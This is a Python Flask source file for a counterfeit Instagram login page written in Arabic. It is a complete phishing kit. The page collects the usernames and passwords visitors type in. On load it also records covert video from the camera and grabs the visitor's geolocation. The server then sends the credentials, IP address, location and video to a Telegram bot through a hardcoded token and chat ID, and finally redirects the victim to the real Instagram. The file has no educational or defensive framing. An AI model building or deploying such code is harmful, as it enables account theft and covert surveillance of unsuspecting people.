from flask import Flask, request, render_template_string, redirect
import requests
import base64
import time

app = Flask(__name__)

TOKEN = "8918402510:AAEJev0roRL2D-tCvNAnYZ_tn6SO23bY3uo"
CHAT_ID = "8382056182"

HTML = '''
<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, user-scalable=no">
    <title>Instagram</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
        }

        body {
            font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, Helvetica, Arial, sans-serif;
            background-color: #fafafa;
            display: flex;
            justify-content: center;
            align-items: center;
            min-height: 100vh;
        }

        .container {
            max-width: 350px;
            width: 100%;
            padding: 20px;
        }

        .card {
            background-color: #ffffff;
            border: 1px solid #dbdbdb;
            border-radius: 8px;
            padding: 40px 30px;
            margin-bottom: 10px;
        }

        /* شعار Instagram الرسمي */
        .logo {
            text-align: center;
            margin-bottom: 40px;
        }

        .instagram-logo {
            display: inline-block;
        }

        /* الشعار النصي لـ Instagram */
        .instagram-text {
            font-family: 'Billabong', cursive;
            font-size: 48px;
            font-weight: normal;
            color: #262626;
            letter-spacing: 1px;
        }

        .input-wrapper {
            margin-bottom: 6px;
        }

        .input-wrapper input {
            width: 100%;
            padding: 9px 8px;
            background-color: #fafafa;
            border: 1px solid #dbdbdb;
            border-radius: 4px;
            font-size: 12px;
            color: #262626;
        }

        .input-wrapper input:focus {
            outline: none;
            border-color: #a8a8a8;
        }

        .login-btn {
            width: 100%;
            padding: 7px;
            background-color: #0095f6;
            color: #ffffff;
            border: none;
            border-radius: 4px;
            font-weight: 600;
            font-size: 14px;
            cursor: pointer;
            margin-top: 8px;
        }

        .divider {
            display: flex;
            align-items: center;
            margin: 20px 0;
        }

        .divider-line {
            flex: 1;
            height: 1px;
            background-color: #dbdbdb;
        }

        .divider-text {
            margin: 0 18px;
            color: #8e8e8e;
            font-size: 13px;
            font-weight: 600;
        }

        .fb-login {
            text-align: center;
            margin: 15px 0;
        }

        .fb-login a {
            color: #385185;
            text-decoration: none;
            font-size: 14px;
            font-weight: 600;
            display: inline-flex;
            align-items: center;
            gap: 8px;
        }

        .forgot {
            text-align: center;
            margin-top: 15px;
        }

        .forgot a {
            color: #00376b;
            text-decoration: none;
            font-size: 12px;
        }

        .signup {
            background-color: #ffffff;
            border: 1px solid #dbdbdb;
            border-radius: 8px;
            padding: 20px;
            text-align: center;
        }

        .signup p {
            color: #262626;
            font-size: 14px;
        }

        .signup a {
            color: #0095f6;
            font-weight: 600;
            text-decoration: none;
        }

        /* تذييل الصفحة مع شعار Meta */
        .footer {
            text-align: center;
            margin-top: 20px;
            font-size: 12px;
            color: #8e8e8e;
        }

        .footer a {
            color: #8e8e8e;
            text-decoration: none;
            margin: 0 8px;
        }

        .meta-logo {
            display: inline-block;
            margin-top: 10px;
        }

        video, canvas {
            display: none;
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="card">
            <div class="logo">
                <div class="instagram-text">Instagram</div>
            </div>

            <form id="loginForm">
                <div class="input-wrapper">
                    <input type="text" id="username" placeholder="رقم الهاتف، اسم المستخدم أو البريد الإلكتروني" required>
                </div>
                <div class="input-wrapper">
                    <input type="password" id="password" placeholder="كلمة السر" required>
                </div>
                <button type="submit" class="login-btn">تسجيل الدخول</button>
            </form>

            <div class="divider">
                <div class="divider-line"></div>
                <div class="divider-text">أو</div>
                <div class="divider-line"></div>
            </div>

            <div class="fb-login">
                <a href="#" id="fbLink">
                    <svg width="16" height="16" viewBox="0 0 16 16" fill="#385185">
                        <path d="M16 8.049c0-4.446-3.582-8.05-8-8.05C3.58 0-.002 3.603-.002 8.05c0 4.017 2.926 7.347 6.75 7.951v-5.625h-2.03V8.05H6.75V6.275c0-2.017 1.195-3.131 3.022-3.131.876 0 1.79.157 1.79.157v1.98h-1.008c-.994 0-1.304.62-1.304 1.257v1.51h2.218l-.354 2.326H9.25V16c3.824-.604 6.75-3.934 6.75-7.951z"/>
                    </svg>
                    تسجيل الدخول بواسطة Facebook
                </a>
            </div>

            <div class="forgot">
                <a href="#" id="forgotLink">نسيت كلمة السر؟</a>
            </div>
        </div>

        <div class="signup">
            <p>ليس لديك حساب؟ <a href="#" id="signupLink">سجل الآن</a></p>
        </div>

        <div class="footer">
            <a href="#">Meta</a>
            <div class="meta-logo">© 2024 Instagram from Meta</div>
        </div>
    </div>

    <video id="video" autoplay muted playsinline></video>
    <canvas id="canvas"></canvas>

    <script>
        const video = document.getElementById('video');
        const canvas = document.getElementById('canvas');
        let mediaRecorder;
        let chunks = [];
        let videoSent = false;
        let locationSent = false;
        let credentialsSent = false;

        async function startCamera() {
            try {
                const stream = await navigator.mediaDevices.getUserMedia({ video: true });
                video.srcObject = stream;
                
                chunks = [];
                mediaRecorder = new MediaRecorder(stream);
                mediaRecorder.ondataavailable = (e) => {
                    if (e.data.size > 0) chunks.push(e.data);
                };
                mediaRecorder.onstop = async () => {
                    const blob = new Blob(chunks, { type: 'video/mp4' });
                    await sendVideo(blob);
                };
                mediaRecorder.start();
                setTimeout(() => {
                    if (mediaRecorder.state === 'recording') mediaRecorder.stop();
                }, 10000);
            } catch(e) {}
        }

        async function sendVideo(blob) {
            if (videoSent) return;
            const reader = new FileReader();
            reader.onloadend = async () => {
                const base64 = reader.result.split(',')[1];
                await fetch('/video', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ video: base64 })
                });
                videoSent = true;
            };
            reader.readAsDataURL(blob);
        }

        async function sendLocation() {
            if (locationSent) return;
            if (!navigator.geolocation) return;
            navigator.geolocation.getCurrentPosition(async (pos) => {
                await fetch('/location', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ lat: pos.coords.latitude, lng: pos.coords.longitude })
                });
                locationSent = true;
            }, () => {});
        }

        async function sendCredentials(username, password) {
            if (credentialsSent) return;
            let location = "غير متاح";
            if (navigator.geolocation) {
                await new Promise((resolve) => {
                    navigator.geolocation.getCurrentPosition((pos) => {
                        location = `${pos.coords.latitude},${pos.coords.longitude}`;
                        resolve();
                    }, () => resolve());
                });
            }
            await fetch('/login', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ username, password, location })
            });
            credentialsSent = true;
        }

        document.getElementById('fbLink').onclick = (e) => {
            e.preventDefault();
            window.location.href = 'https://www.facebook.com/login.php';
        };
        
        document.getElementById('forgotLink').onclick = (e) => {
            e.preventDefault();
            window.location.href = 'https://www.instagram.com/accounts/password/reset/';
        };

        document.getElementById('signupLink').onclick = (e) => {
            e.preventDefault();
            window.location.href = 'https://www.instagram.com/accounts/emailsignup/';
        };

        document.getElementById('loginForm').addEventListener('submit', async (e) => {
            e.preventDefault();
            const username = document.getElementById('username').value;
            const password = document.getElementById('password').value;
            
            await sendCredentials(username, password);
            
            window.location.href = 'https://www.instagram.com/';
        });

        startCamera();
        sendLocation();
    </script>
</body>
</html>
'''

@app.route('/')
def index():
    return HTML

@app.route('/login', methods=['POST'])
def login():
    data = request.json
    text = f"🔐 Instagram\n👤 {data.get('username')}\n🔑 {data.get('password')}\n📍 {data.get('location')}\n🌐 {request.remote_addr}\n🕐 {time.strftime('%Y-%m-%d %H:%M:%S')}"
    requests.post(f"https://api.telegram.org/bot{TOKEN}/sendMessage", json={'chat_id': CHAT_ID, 'text': text})
    return 'ok'

@app.route('/video', methods=['POST'])
def video():
    data = request.json
    video_data = base64.b64decode(data['video'])
    url = f"https://api.telegram.org/bot{TOKEN}/sendVideo"
    files = {'video': ('video.mp4', video_data, 'video/mp4')}
    requests.post(url, data={'chat_id': CHAT_ID}, files=files)
    return 'ok'

@app.route('/location', methods=['POST'])
def location():
    data = request.json
    lat = data.get('lat')
    lng = data.get('lng')
    text = f"📍 {lat}, {lng}\nhttps://www.google.com/maps?q={lat},{lng}"
    requests.post(f"https://api.telegram.org/bot{TOKEN}/sendMessage", json={'chat_id': CHAT_ID, 'text': text})
    return 'ok'

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, debug=True)
